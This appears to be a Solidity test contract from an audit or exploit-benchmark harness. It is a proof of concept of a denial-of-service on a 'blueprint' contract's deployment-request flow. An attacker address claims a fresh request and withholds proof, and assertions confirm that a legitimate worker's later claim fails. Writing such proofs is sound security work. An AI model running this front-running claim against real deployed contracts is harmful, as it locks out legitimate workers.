// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L01_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    address internal legitWorker = address(0xCAFE);

    function _createRequest(bytes32 pid) internal returns (bytes32 reqId) {
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(legitWorker);

        // Probe before: legit worker claims request A successfully
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createRequest(pidA);
        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidA, reqA
        );
        vm.prank(legitWorker);
        bool okBefore = _probe("claimDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit claim before attack failed");

        // Create fresh request B
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createRequest(pidB);

        // Attacker mass-claims request B, binding it to attacker and withholding proof
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Probe after: legit worker tries to claim fresh request B -> must revert
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidB, reqB
        );
        vm.prank(legitWorker);
        bool okAfter = _probe("claimDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legit claim after attack succeeded (no DoS)");
    }
}
